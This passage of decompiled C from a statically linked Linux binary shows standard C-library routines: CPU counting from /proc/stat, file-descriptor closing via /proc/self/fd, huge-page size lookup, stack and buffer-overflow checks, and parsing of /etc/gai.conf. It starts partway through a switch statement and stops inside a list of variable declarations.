    pcVar3 = (char *)0xffffffffffff8000;
    break;
  case 0x73:
    goto switchD_00459928_caseD_73;
  case 0x74:
    pcVar3 = (char *)0xffffffff;
    break;
  case 0x76:
    pcVar3 = (char *)0xffff;
    break;
  case 0x77:
    pcVar3 = (char *)0x1000;
    break;
  case 0x78:
    goto switchD_00459928_caseD_78;
  case 0x7d:
    goto switchD_00459928_caseD_7d;
  case 0x7e:
    goto switchD_00459928_caseD_7e;
  default:
    pcVar3 = (char *)0x100;
  }
LAB_00459880:
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return pcVar3;
  }
LAB_00459c15:
  FUN_0045c240();
}

// ---- FUN_0045a9b0 @ 0045a9b0 ----

int FUN_0045a9b0(void)

{
  int iVar1;
  long lVar2;
  char *pcVar3;
  int iVar4;
  long lVar5;
  char *pcVar6;
  char *pcVar7;
  long in_FS_OFFSET;
  char local_448 [768];
  char local_148 [256];
  char local_48 [8];
  long local_40;
  
  iVar4 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_0045a3e0("/proc/stat",0x80000);
  if (iVar1 == -1) {
LAB_0045aa50:
    if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
      return iVar4;
    }
LAB_0045abbe:
    FUN_0045c240();
  }
  iVar4 = 0;
  pcVar3 = local_48;
  pcVar6 = local_48;
LAB_0045aa10:
  lVar5 = (long)pcVar6 - (long)pcVar3;
  lVar2 = thunk_FUN_0043e500(pcVar3,10,lVar5);
  pcVar7 = pcVar6;
  if (lVar2 == 0) {
    if ((pcVar3 != local_448) && (pcVar6 == local_48)) {
      pcVar6 = local_448 + lVar5;
      FUN_0045c2c0(local_448,pcVar3,lVar5,0x400);
      lVar2 = FUN_0045a510(iVar1,pcVar6,0x400 - lVar5);
      if (-1 < lVar2) {
        pcVar6 = pcVar6 + lVar2;
        lVar2 = thunk_FUN_0043e500(local_448,10,(long)pcVar6 - (long)local_448);
        while (pcVar3 = local_448, pcVar7 = pcVar6, lVar2 == 0) {
          if (pcVar6 != local_48) goto LAB_0045aa3e;
          lVar2 = FUN_0045a510(iVar1,local_148,0x100);
          if (lVar2 < 0) goto LAB_0045aa48;
          pcVar6 = local_148 + lVar2;
          lVar2 = thunk_FUN_0043e500(local_148,10,lVar2);
          local_148[0] = '\n';
        }
        goto LAB_0045aa35;
      }
LAB_0045aa48:
      FUN_0045a210(iVar1);
      goto LAB_0045aa50;
    }
  }
  else {
LAB_0045aa35:
    pcVar6 = (char *)(lVar2 + 1);
    if (pcVar7 < pcVar6) {
      if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
        FUN_004200d0("*cp <= *re","../sysdeps/unix/sysv/linux/getsysstats.c",0x67,"next_line");
      }
      goto LAB_0045abbe;
    }
  }
LAB_0045aa3e:
  if ((((pcVar7 == pcVar3) || (*pcVar3 != 'c')) || (pcVar3[1] != 'p')) || (pcVar3[2] != 'u'))
  goto LAB_0045aa48;
  iVar4 = iVar4 + (uint)((int)pcVar3[3] - 0x30U < 10);
  pcVar3 = pcVar6;
  pcVar6 = pcVar7;
  goto LAB_0045aa10;
}

// ---- FUN_0045b420 @ 0045b420 ----

undefined8 FUN_0045b420(int param_1,char param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  long lVar6;
  uint uVar7;
  undefined1 *puVar8;
  char *pcVar9;
  undefined8 uVar10;
  undefined1 *puVar11;
  long in_FS_OFFSET;
  undefined1 local_448 [16];
  ushort local_438;
  byte local_435;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar4 = FUN_0045a3e0("/proc/self/fd/",0x10000,0);
  if (iVar4 == -1) {
    if ((*(int *)(in_FS_OFFSET + -0x18) - 0x17U < 2 || *(int *)(in_FS_OFFSET + -0x18) == 0xc) &&
       (param_2 != '\0')) {
      iVar4 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar5 = FUN_0045a1e0(iVar4), iVar5 != 0) {
          if (((iVar5 == -1) && (*(int *)(in_FS_OFFSET + -0x18) != 9)) ||
             (iVar4 = iVar4 + 1, iVar4 == 0x7fffffff)) break;
        }
      }
      iVar4 = FUN_0045a3e0("/proc/self/fd/",0x10000,0);
      if (iVar4 != -1) goto LAB_0045b46b;
    }
    uVar10 = 0;
  }
  else {
LAB_0045b46b:
LAB_0045b480:
    do {
      lVar6 = FUN_004a7e00(iVar4,local_448,0x400);
      if (lVar6 == -1) break;
      if (lVar6 == 0) {
        uVar10 = 1;
        goto LAB_0045b54d;
      }
      puVar1 = local_448 + lVar6;
      bVar3 = false;
      puVar11 = local_448 + local_438;
      puVar8 = local_448;
      bVar2 = local_435;
      if (local_435 == 0x2e) goto LAB_0045b528;
      while( true ) {
        uVar7 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar9 = puVar8 + 0x13;
          iVar5 = 0;
          do {
            pcVar9 = pcVar9 + 1;
            iVar5 = (int)(char)((char)uVar7 + -0x30) + iVar5 * 10;
            uVar7 = (uint)*pcVar9;
          } while (uVar7 - 0x30 < 10);
        }
        else {
          iVar5 = 0;
        }
        if (iVar4 == iVar5) goto LAB_0045b528;
        if (iVar5 < param_1) goto LAB_0045b528;
        FUN_0045a1e0();
        if (puVar1 == puVar11) break;
        bVar3 = true;
        puVar8 = puVar11;
        while( true ) {
          bVar2 = puVar8[0x13];
          puVar11 = puVar8 + *(ushort *)(puVar8 + 0x10);
          if (bVar2 != 0x2e) break;
LAB_0045b528:
          puVar8 = puVar11;
          if (puVar1 == puVar11) {
            if (!bVar3) goto LAB_0045b480;
            goto LAB_0045b536;
          }
        }
      }
LAB_0045b536:
      lVar6 = FUN_00459ed0(iVar4,0,0);
    } while (-1 < lVar6);
    uVar10 = 0;
LAB_0045b54d:
    FUN_0045a1e0(iVar4);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar10;
}

// ---- FUN_0045bab0 @ 0045bab0 ----

void FUN_0045bab0(ulong param_1,ulong *param_2,uint *param_3)

{
  char cVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  char *pcVar6;
  ulong uVar7;
  undefined1 *puVar8;
  long in_FS_OFFSET;
  undefined1 local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *param_2 = 0;
  *param_3 = 0;
  if (param_1 == 0) {
    lVar4 = 0;
    iVar2 = FUN_0045a3e0("/proc/meminfo",0);
    if (iVar2 != -1) {
      while( true ) {
        lVar5 = FUN_004a8ca0(iVar2,local_448,0x1ff,lVar4);
        if (lVar5 < 0) break;
        local_448[lVar5] = 0;
        lVar5 = thunk_FUN_0043f7e0(local_448,"Hugepagesize:");
        if (lVar5 != 0) {
          cVar1 = *(char *)(lVar5 + 0xe);
          if (((byte)(cVar1 - 0x30U) < 10) || (cVar1 == ' ')) {
            pcVar6 = (char *)(lVar5 + 0xf);
            lVar4 = 0;
            do {
              if (cVar1 != ' ') {
                lVar4 = (long)(char)(cVar1 + -0x30) + lVar4 * 10;
              }
              while( true ) {
                cVar1 = *pcVar6;
                pcVar6 = pcVar6 + 1;
                if ((byte)(cVar1 - 0x30U) < 10) break;
                if (cVar1 != ' ') {
                  uVar7 = lVar4 << 10;
                  FUN_0045a1e0(iVar2);
                  *param_2 = uVar7;
                  if (uVar7 != 0) {
                    iVar2 = 0;
                    for (; (uVar7 & 1) == 0; uVar7 = uVar7 >> 1 | 0x8000000000000000) {
                      iVar2 = iVar2 + 1;
                    }
                    *param_3 = iVar2 << 0x1a | 0x40000;
                  }
                  goto LAB_0045bbf3;
                }
              }
            } while( true );
          }
          break;
        }
        lVar5 = thunk_FUN_0043ede0(local_448,10);
        if (lVar5 == 0) break;
        lVar4 = (lVar5 - (long)local_448) + 1 + lVar4;
      }
      FUN_0045a1e0(iVar2);
    }
    *param_2 = 0;
  }
  else {
    iVar2 = FUN_0045a3e0("/sys/kernel/mm/hugepages",0x10000,0);
    if (iVar2 != -1) {
LAB_0045bb30:
      lVar4 = FUN_004a7e00(iVar2,local_448,0x400);
      if (1 < lVar4 + 1U) {
        puVar8 = local_448;
LAB_0045bb6d:
        if (puVar8[0x13] == '.') goto LAB_0045bb60;
        iVar3 = thunk_FUN_0043ecd0(puVar8 + 0x13,"hugepages-",10);
        if ((iVar3 != 0) || (cVar1 = puVar8[0x1d], 9 < (byte)(cVar1 - 0x30U))) goto LAB_0045bb60;
        lVar5 = 0;
        pcVar6 = puVar8 + 0x1e;
        do {
          lVar5 = (long)(char)(cVar1 + -0x30) + lVar5 * 10;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while ((byte)(cVar1 - 0x30U) < 10);
        if (param_1 != lVar5 * 0x400) goto LAB_0045bb60;
        *param_2 = param_1;
        iVar3 = 0;
        for (; (param_1 & 1) == 0; param_1 = param_1 >> 1 | 0x8000000000000000) {
          iVar3 = iVar3 + 1;
        }
        *param_3 = iVar3 << 0x1a | 0x40000;
      }
      FUN_0045a1e0(iVar2);
    }
  }
LAB_0045bbf3:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_0045c240();
LAB_0045bb60:
  puVar8 = puVar8 + *(ushort *)(puVar8 + 0x10);
  if (puVar8 == local_448 + lVar4) goto LAB_0045bb30;
  goto LAB_0045bb6d;
}

// ---- FUN_0045c240 @ 0045c240 ----

void FUN_0045c240(void)

{
  FUN_0045c060("stack smashing detected");
}

// ---- FUN_0045c260 @ 0045c260 ----

void FUN_0045c260(undefined8 param_1,ulong param_2,int param_3,ulong param_4,undefined8 param_5,
                 undefined8 param_6)

{
  if (param_2 <= param_4) {
    FUN_0042c7f0(param_1,param_2,param_5,param_6,(0 < param_3) * '\x02');
    return;
  }
  FUN_0045c010();
}

// ---- FUN_0045c288 @ 0045c288 ----

void FUN_0045c288(void)

{
  FUN_0045c010();
}

// ---- FUN_0045c2a0 @ 0045c2a0 ----

void FUN_0045c2a0(undefined8 param_1,undefined8 param_2,ulong param_3,ulong param_4)

{
  if (param_3 <= param_4) {
    thunk_FUN_0043e600();
    return;
  }
  FUN_0045c060("buffer overflow detected");
}

// ---- FUN_0045c2c0 @ 0045c2c0 ----

void FUN_0045c2c0(undefined8 param_1,undefined8 param_2,ulong param_3,ulong param_4)

{
  if (param_3 <= param_4) {
    thunk_FUN_0043e6f0();
    return;
  }
  FUN_0045c060("buffer overflow detected");
}

// ---- FUN_0045c2e0 @ 0045c2e0 ----

void FUN_0045c2e0(undefined8 param_1,undefined8 param_2,ulong param_3,ulong param_4)

{
  if (param_3 <= param_4) {
    thunk_FUN_0043e7e0();
    return;
  }
  FUN_0045c060("buffer overflow detected");
}

// ---- FUN_0045f290 @ 0045f290 ----

void FUN_0045f290(void)

{
  undefined8 *puVar1;
  ushort uVar2;
  undefined8 uVar3;
  char cVar4;
  undefined4 uVar5;
  int iVar6;
  uint uVar7;
  uint *puVar8;
  long lVar9;
  undefined1 *puVar10;
  undefined *puVar11;
  undefined8 *puVar12;
  undefined8 *puVar13;
  undefined8 *puVar14;
  uint *puVar15;
  undefined8 *puVar16;
  ulong uVar17;
  ulong uVar18;
  long lVar19;
  ulong uVar20;
  uint uVar21;
  char *pcVar22;
  ulong uVar23;
  ushort *puVar24;
  uint *puVar25;
  ushort *puVar26;
  char *pcVar27;
  char *pcVar28;
  long *plVar29;
  undefined8 **ppuVar30;
  ulong uVar31;
  char *pcVar32;
  long in_FS_OFFSET;
  bool bVar33;
  long local_150;
  undefined *local_148;
  undefined *local_140;
  char local_12a;
  char local_129;
  undefined8 *local_128;
  long local_120;
  undefined8 *local_118;
  long local_110;
  char *local_108;
  undefined8 local_100;
  char *local_f8;
  char *local_f0;
  int local_e8;
  int local_e4;
  int local_e0;
  uint local_dc;
  undefined1 local_d8 [88];
  undefined8 local_80;
  undefined8 uStack_78;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_12a = '\0';
  local_128 = (undefined8 *)0x0;
  local_120 = 0;
  local_118 = (undefined8 *)0x0;
  local_110 = 0;
  local_129 = '\0';
  puVar8 = (uint *)FUN_0042bf70("/etc/gai.conf",&DAT_00516efc);
  if (puVar8 != (uint *)0x0) {
    uVar5 = FUN_0049ec20(puVar8);
    iVar6 = FUN_00459ea0(uVar5,local_d8);
    if (iVar6 == 0) {
      local_108 = (char *)0x0;
      uVar21 = *puVar8;
      local_100 = 0;
      *puVar8 = uVar21 | 0x8000;
      if ((uVar21 & 0x10) == 0) {
        bVar33 = false;
        puVar25 = (uint *)0x0;
        local_150 = 0;
        do {
          lVar9 = FUN_00494320(&local_108,&local_100,puVar8);
          pcVar22 = local_108;
          if (lVar9 < 1) break;
          puVar10 = (undefined1 *)thunk_FUN_0043ea70(local_108,0x23);
          local_f8 = pcVar22;
          if (puVar10 != (undefined1 *)0x0) {
            *puVar10 = 0;
            local_f8 = local_108;
          }
          cVar4 = *local_f8;
          puVar24 = *(ushort **)(in_FS_OFFSET + -0x40);
          uVar2 = puVar24[cVar4];
          pcVar22 = local_f8;
          while ((uVar2 & 0x2000) != 0) {
            pcVar22 = pcVar22 + 1;
            cVar4 = *pcVar22;
            uVar2 = puVar24[cVar4];
          }
          pcVar28 = pcVar22;
          if (cVar4 != '\0') {
            while ((uVar2 & 0x2000) == 0) {
              lVar9 = (long)pcVar28[1];
              if (pcVar28[1] == '\0') {
                uVar2 = *puVar24;
                lVar19 = (long)(pcVar28 + 1) - (long)pcVar22;
                puVar26 = puVar24;
                goto LAB_0045f482;
              }
              pcVar28 = pcVar28 + 1;
              uVar2 = puVar24[lVar9];
            }
            *pcVar28 = '\0';
            puVar24 = *(ushort **)(in_FS_OFFSET + -0x40);
            lVar9 = (long)pcVar28[1];
            lVar19 = (long)pcVar28 - (long)pcVar22;
            uVar2 = puVar24[lVar9];
            puVar26 = puVar24 + lVar9;
LAB_0045f482:
            pcVar32 = pcVar28 + 1;
            if ((uVar2 & 0x2000) != 0) {
              pcVar28 = pcVar28 + 2;
              do {
                pcVar32 = pcVar28;
                lVar9 = (long)*pcVar32;
                puVar26 = puVar24 + lVar9;
                pcVar28 = pcVar32 + 1;
              } while ((*puVar26 & 0x2000) != 0);
            }
            pcVar28 = pcVar32;
            if ((char)lVar9 == '\0') {
              if (pcVar32 != pcVar22) {
                pcVar27 = pcVar32;
                if ((*puVar26 & 0x2000) != 0) {
LAB_0045f540:
                  do {
                    pcVar27 = pcVar27 + 1;
                    lVar9 = (long)*pcVar27;
                  } while ((*(byte *)((long)puVar24 + lVar9 * 2 + 1) & 0x20) != 0);
                  goto LAB_0045f556;
                }
LAB_0045f574:
                *pcVar28 = '\0';
                if (lVar19 == 7) {
                  iVar6 = thunk_FUN_0043eb60(pcVar22,"scopev4");
                  if (iVar6 == 0) {
                    pcVar22 = (char *)0x0;
                    *(undefined4 *)(in_FS_OFFSET + -0x18) = 0;
                    puVar10 = (undefined1 *)thunk_FUN_0043ea70(pcVar32,0x2f);
                    if (puVar10 != (undefined1 *)0x0) {
                      *puVar10 = 0;
                      pcVar22 = puVar10 + 1;
                    }
                    iVar6 = FUN_004ab9f0(10,pcVar32,&local_e8);
                    if (iVar6 == 0) {
                      iVar6 = FUN_004ab9f0(2,pcVar32,&local_dc);
                      if (iVar6 != 0) {
                        if (pcVar22 == (char *)0x0) {
                          uVar31 = 0x20;
                        }
                        else {
                          uVar31 = FUN_0048eb30(pcVar22,&local_f0,10);
                          if ((((local_f0 == pcVar22) || (*local_f0 != '\0')) ||
                              (uVar31 == 0xffffffffffffffff)) || (0x20 < uVar31)) goto LAB_0045f5e0;
                        }
                        uVar20 = FUN_0048eb30(pcVar27,&local_f0,10);
                        uVar21 = local_dc;
                        if (((pcVar27 != local_f0) && (*local_f0 == '\0')) &&
                           ((uVar20 != 0xffffffffffffffff && (uVar20 < 0x80000000)))) {
                          puVar15 = (uint *)FUN_0043c4b0(0x18);
                          if (puVar15 == (uint *)0x0) goto LAB_0045f870;
                          if (uVar31 == 0) {
                            uVar21 = 0;
                            uVar7 = 0;
                          }
                          else {
                            uVar7 = -1 << (-(char)(uVar31 + 0x60) & 0x1fU);
                            uVar7 = uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8
                                    | uVar7 << 0x18;
                            uVar21 = uVar21 & uVar7;
                          }
                          local_150 = local_150 + 1;
                          puVar15[1] = uVar7;
                          *(uint **)(puVar15 + 4) = puVar25;
                          bVar33 = (bool)(bVar33 | uVar31 + 0x60 == 0x60);
                          *puVar15 = uVar21;
                          puVar15[2] = (uint)uVar20;
                          puVar25 = puVar15;
                        }
                      }
                    }
                    else if ((local_e8 == 0 && local_e4 == 0) && (local_e0 == -0x10000)) {
                      if (pcVar22 == (char *)0x0) {
                        lVar9 = 0x80;
                      }
                      else {
                        lVar9 = FUN_0048eb30(pcVar22,&local_f0,10);
                        if ((((local_f0 == pcVar22) || (*local_f0 != '\0')) || (lVar9 == -1)) ||
                           (0x20 < lVar9 - 0x60U)) goto LAB_0045f5e0;
                      }
                      uVar31 = FUN_0048eb30(pcVar27,&local_f0,10);
                      uVar21 = local_dc;
                      if (((pcVar27 != local_f0) && (*local_f0 == '\0')) &&
                         ((uVar31 != 0xffffffffffffffff && (uVar31 < 0x80000000)))) {
                        puVar15 = (uint *)FUN_0043c4b0(0x18);
                        if (puVar15 == (uint *)0x0) goto LAB_0045f870;
                        uVar7 = 0;
                        if (lVar9 != 0x60) {
                          uVar7 = -1 << (-(char)lVar9 & 0x1fU);
                        }
                        local_150 = local_150 + 1;
                        *(uint **)(puVar15 + 4) = puVar25;
                        uVar7 = uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 |
                                uVar7 << 0x18;
                        puVar15[1] = uVar7;
                        *puVar15 = uVar7 & uVar21;
                        puVar15[2] = (uint)uVar31;
                        bVar33 = (bool)(bVar33 | lVar9 == 0x60);
                        puVar25 = puVar15;
                      }
                    }
                  }
                }
                else if (lVar19 < 8) {
                  if (lVar19 == 5) {
                    iVar6 = thunk_FUN_0043eb60(pcVar22,"label");
                    if (iVar6 == 0) {
                      pcVar22 = &local_12a;
                      plVar29 = &local_120;
                      ppuVar30 = &local_128;
                      goto LAB_0045f856;
                    }
                  }
                  else if ((lVar19 == 6) &&
                          (iVar6 = thunk_FUN_0043eb60(pcVar22,"reload"), iVar6 == 0)) {
                    iVar6 = thunk_FUN_0043eb60(pcVar32,&DAT_00516f14);
                    DAT_00563944 = (uint)(iVar6 == 0);
                    if (iVar6 == 0) {
                      DAT_00563940 = 1;
                    }
                  }
                }
                else if ((lVar19 == 10) &&
                        (iVar6 = thunk_FUN_0043eb60(pcVar22,"precedence"), iVar6 == 0)) {
                  pcVar22 = &local_129;
                  plVar29 = &local_110;
                  ppuVar30 = &local_118;
LAB_0045f856:
                  cVar4 = FUN_0045f0f0(ppuVar30,plVar29,pcVar22,pcVar32,pcVar27,&local_f8);
                  if (cVar4 == '\0') {
LAB_0045f870:
                    FUN_0043c9f0(local_108);
                    FUN_0042b970(puVar8);
                    puVar13 = local_128;
                    goto joined_r0x0045f89c;
                  }
                }
              }
            }
            else {
              do {
                pcVar27 = pcVar28;
                if ((*(byte *)((long)puVar24 + lVar9 * 2 + 1) & 0x20) != 0) {
                  if (pcVar27 == pcVar22) goto LAB_0045f5e0;
                  *pcVar27 = '\0';
                  puVar24 = *(ushort **)(in_FS_OFFSET + -0x40);
                  lVar9 = (long)pcVar27[1];
                  puVar26 = puVar24 + lVar9;
                  goto LAB_0045f519;
                }
                lVar9 = (long)pcVar27[1];
                pcVar28 = pcVar27 + 1;
              } while (pcVar27[1] != '\0');
              if (pcVar27 + 1 != pcVar22) {
                lVar9 = 0;
                puVar26 = puVar24;
LAB_0045f519:
                pcVar27 = pcVar27 + 1;
                if ((*puVar26 & 0x2000) != 0) goto LAB_0045f540;
LAB_0045f556:
                cVar4 = (char)lVar9;
                pcVar28 = pcVar27;
                while ((cVar4 != '\0' && ((*(byte *)((long)puVar24 + lVar9 * 2 + 1) & 0x20) == 0)))
                {
                  cVar4 = pcVar28[1];
                  lVar9 = (long)cVar4;
                  pcVar28 = pcVar28 + 1;
                }
                goto LAB_0045f574;
              }
            }
          }
LAB_0045f5e0:
        } while ((*puVar8 & 0x10) == 0);
        lVar9 = local_120;
        FUN_0043c9f0(local_108);
        FUN_0042b970(puVar8);
        if (lVar9 != 0) {
          iVar6 = (int)lVar9;
          if (local_12a == '\0') {
            lVar9 = lVar9 + 1;
            uVar31 = lVar9 * 0x18;
            puVar11 = (undefined *)FUN_0043c4b0(uVar31);
            puVar13 = local_128;
            if (puVar11 != (undefined *)0x0) {
              uVar17 = (long)iVar6 * 0x18;
              uVar20 = uVar31;
              if (uVar31 <= uVar17) {
                uVar20 = uVar17;
              }
              uVar23 = uVar20 + (long)iVar6 * -0x18;
              if (uVar31 < uVar23) {
                uVar31 = uVar23;
              }
              uVar18 = (uVar17 - uVar20) + uVar31;
              if (CARRY8(uVar17 - uVar20,uVar31)) {
                uVar18 = uVar31;
              }
              lVar19 = FUN_0045c300(puVar11 + uVar17,0,0x10,uVar18 + (uVar23 - uVar31));
              *(undefined8 *)(lVar19 + 0x10) = 0x100000000;
              goto LAB_0045f63c;
            }
          }
          else {
            puVar11 = (undefined *)FUN_0043c4b0(lVar9 * 0x18);
            puVar13 = local_128;
            if (puVar11 != (undefined *)0x0) {
LAB_0045f63c:
              puVar13 = local_128;
              if (0 < iVar6) {
                puVar16 = (undefined8 *)(puVar11 + (long)iVar6 * 0x18 + -0x18);
                puVar14 = local_128;
                do {
                  uVar3 = puVar14[1];
                  puVar12 = puVar16 + -3;
                  *puVar16 = *puVar14;
                  puVar16[1] = uVar3;
                  puVar1 = puVar14 + 2;
                  puVar14 = (undefined8 *)puVar14[3];
                  puVar16[2] = *puVar1;
                  puVar16 = puVar12;
                } while (puVar12 !=
                         (undefined8 *)
                         (puVar11 + (ulong)(iVar6 - 1) * -0x18 + (long)iVar6 * 0x18 + -0x30));
              }
              while (puVar13 != (undefined8 *)0x0) {
                puVar14 = (undefined8 *)puVar13[3];
                FUN_0043c9f0(puVar13);
                puVar13 = puVar14;
              }
              local_128 = (undefined8 *)0x0;
              FUN_00484300(puVar11,lVar9,0x18,&LAB_0045e180);
              lVar9 = local_110;
              goto joined_r0x0045f6f5;
            }
          }
joined_r0x0045f89c:
          while (puVar14 = local_118, puVar13 != (undefined8 *)0x0) {
            puVar14 = (undefined8 *)puVar13[3];
            FUN_0043c9f0(puVar13);
            puVar13 = puVar14;
          }
          while (puVar14 != (undefined8 *)0x0) {
            puVar13 = (undefined8 *)puVar14[3];
            FUN_0043c9f0(puVar14);
            puVar14 = puVar13;
          }
          while (puVar25 != (uint *)0x0) {
            puVar8 = *(uint **)(puVar25 + 4);
            FUN_0043c9f0(puVar25);
            puVar25 = puVar8;
          }
          goto LAB_0045fc87;
        }
        puVar11 = &DAT_00521f80;
        lVar9 = local_110;
joined_r0x0045f6f5:
        local_110 = lVar9;
        if (lVar9 == 0) {
          local_140 = &DAT_00521f00;
        }
        else {
          iVar6 = (int)lVar9;
          if (local_129 == '\0') {
            uVar31 = (lVar9 + 1) * 0x18;
            local_140 = (undefined *)FUN_0043c4b0(uVar31);
            if (local_140 == (undefined *)0x0) goto LAB_0046002b;
            uVar17 = (long)iVar6 * 0x18;
            uVar20 = uVar31;
            if (uVar31 <= uVar17) {
              uVar20 = uVar17;
            }
            uVar23 = uVar20 + (long)iVar6 * -0x18;
            if (uVar31 < uVar23) {
              uVar31 = uVar23;
            }
            uVar18 = (uVar17 - uVar20) + uVar31;
            if (CARRY8(uVar17 - uVar20,uVar31)) {
              uVar18 = uVar31;
            }
            lVar19 = FUN_0045c300(local_140 + uVar17,0,0x10,(uVar23 - uVar31) + uVar18);
            *(undefined8 *)(lVar19 + 0x10) = 0x2800000000;
            lVar9 = lVar9 + 1;
          }
          else {
            local_140 = (undefined *)FUN_0043c4b0(lVar9 * 0x18);
            if (local_140 == (undefined *)0x0) {
LAB_0046002b:
              puVar13 = local_128;
              if (puVar11 != &DAT_00521f80) {
                FUN_0043c9f0(puVar11);
                puVar13 = local_128;
              }
              goto joined_r0x0045f89c;
            }
          }
          puVar13 = local_118;
          if (0 < iVar6) {
            puVar16 = (undefined8 *)(local_140 + (long)iVar6 * 0x18 + -0x18);
            puVar14 = local_118;
            do {
              uVar3 = puVar14[1];
              puVar12 = puVar16 + -3;
              *puVar16 = *puVar14;
              puVar16[1] = uVar3;
              puVar1 = puVar14 + 2;
              puVar14 = (undefined8 *)puVar14[3];
              puVar16[2] = *puVar1;
              puVar16 = puVar12;
            } while ((undefined8 *)
                     (local_140 + (ulong)(iVar6 - 1) * -0x18 + (long)iVar6 * 0x18 + -0x30) !=
                     puVar12);
          }
          while (puVar13 != (undefined8 *)0x0) {
            puVar14 = (undefined8 *)puVar13[3];
            FUN_0043c9f0(puVar13);
            puVar13 = puVar14;
          }
          local_118 = (undefined8 *)0x0;
          FUN_00484300(local_140,lVar9,0x18,&LAB_0045e180);
        }
        if (local_150 == 0) {
          local_148 = &DAT_00522040;
        }
        else {
          iVar6 = (int)local_150;
          if (bVar33) {
            local_148 = (undefined *)FUN_0043c4b0(local_150 * 0xc);
            if (local_148 == (undefined *)0x0) {
LAB_0045fff1:
              if (puVar11 != &DAT_00521f80) {
                FUN_0043c9f0(puVar11);
              }
              puVar13 = local_128;
              if (local_140 != &DAT_00521f00) {
                FUN_0043c9f0();
                puVar13 = local_128;
              }
              goto joined_r0x0045f89c;
            }
          }
          else {
            local_150 = local_150 + 1;
            local_148 = (undefined *)FUN_0043c4b0(local_150 * 0xc);
            if (local_148 == (undefined *)0x0) goto LAB_0045fff1;
            *(undefined8 *)(local_148 + (long)iVar6 * 0xc) = 0;
            *(undefined4 *)(local_148 + (long)iVar6 * 0xc + 8) = 0xe;
          }
          if (0 < iVar6) {
            puVar13 = (undefined8 *)(local_148 + (long)iVar6 * 0xc + -0xc);
            puVar8 = puVar25;
            do {
              puVar14 = (undefined8 *)((long)puVar13 + -0xc);
              *puVar13 = *(undefined8 *)puVar8;
              *(uint *)(puVar13 + 1) = puVar8[2];
              puVar8 = *(uint **)(puVar8 + 4);
              puVar13 = puVar14;
            } while (puVar14 !=
                     (undefined8 *)
                     (local_148 + (ulong)(iVar6 - 1) * -0xc + (long)iVar6 * 0xc + -0x18));
          }
          while (puVar25 != (uint *)0x0) {
            puVar8 = *(uint **)(puVar25 + 4);
            FUN_0043c9f0(puVar25);
            puVar25 = puVar8;
          }
          FUN_00484300(local_148,local_150,0xc,FUN_0045e1a0);
        }
      }
      else {
        puVar11 = &DAT_00521f80;
        FUN_0042b970(puVar8);
        local_140 = &DAT_00521f00;
        local_148 = &DAT_00522040;
      }
      bVar33 = DAT_00563950 != &DAT_00521f80;
      DAT_00563950 = puVar11;
      if (bVar33) {
        FUN_0043c9f0();
      }
      puVar11 = DAT_00563948;
      DAT_00563948 = local_140;
      if (puVar11 != &DAT_00521f00) {
        FUN_0043c9f0();
      }
      puVar11 = DAT_00563958;
      DAT_00563958 = local_148;
      if (puVar11 != &DAT_00522040) {
        FUN_0043c9f0();
      }
      DAT_00563930 = local_80;
      DAT_00563938 = uStack_78;
      goto LAB_0045fcd6;
    }
    FUN_0042b970(puVar8);
  }
LAB_0045fc87:
  if (DAT_00563950 != &DAT_00521f80) {
    DAT_00563950 = &DAT_00521f80;
    FUN_0043c9f0();
  }
  if (DAT_00563948 != &DAT_00521f00) {
    DAT_00563948 = &DAT_00521f00;
    FUN_0043c9f0();
  }
  if (DAT_00563958 != &DAT_00522040) {
    DAT_00563958 = &DAT_00522040;
    FUN_0043c9f0();
  }
LAB_0045fcd6:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return;
}

// ---- FUN_004600d0 @ 004600d0 ----
int FUN_004600d0(ulong *param_1,char *param_2,uint *param_3,ulong *param_4)

{
  long *plVar1;
  undefined2 *puVar2;
  undefined4 uVar3;
  char *pcVar4;
  undefined8 uVar5;
  ulong *******pppppppuVar6;
  undefined1 auVar7 [8];
  undefined4 uVar8;
  char cVar9;
  char cVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  undefined4 uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  ulong *puVar19;
  ulong *puVar20;
  ulong *puVar21;
  ulong *******pppppppuVar22;
  code *pcVar23;
  ulong *puVar24;
  byte bVar25;
  uint uVar26;
  long lVar27;
  char **ppcVar28;
  long lVar29;
  ulong uVar30;
  char *pcVar31;
  undefined2 *puVar32;
  undefined4 *puVar33;
  undefined8 *puVar34;
  undefined8 *puVar35;
  ulong *******pppppppuVar36;
  ulong *******pppppppuVar37;
  char cVar38;
  ulong uVar39;
  int iVar40;
  uint *puVar41;
  uint *puVar42;
  ulong uVar43;
  long lVar44;
  long *in_FS_OFFSET;
  bool bVar45;
  bool bVar46;
  byte bVar47;
  char local_ad1;
  undefined1 *local_ad0;
  ulong *local_ac8;
  long local_ac0;
  ulong *local_ab8;
  ulong *local_ab0;
  char local_aa2;
  char local_aa1;
  uint local_aa0;
  uint local_a9c;
  ulong local_a98;
  undefined2 *local_a90;
  ulong local_a88;
  long local_a80;
  char *local_a78;
  int local_a70;
  ulong *******local_a68;
  ulong *puStack_a60;
  ulong *puStack_a58;
  char cStack_a50;
  char cStack_a4f;
  undefined6 uStack_a4e;
  ulong *local_a48;
  int local_a40;
  undefined4 local_a3c;
  undefined8 local_a28;
  undefined8 uStack_a20;
  undefined8 local_a18;
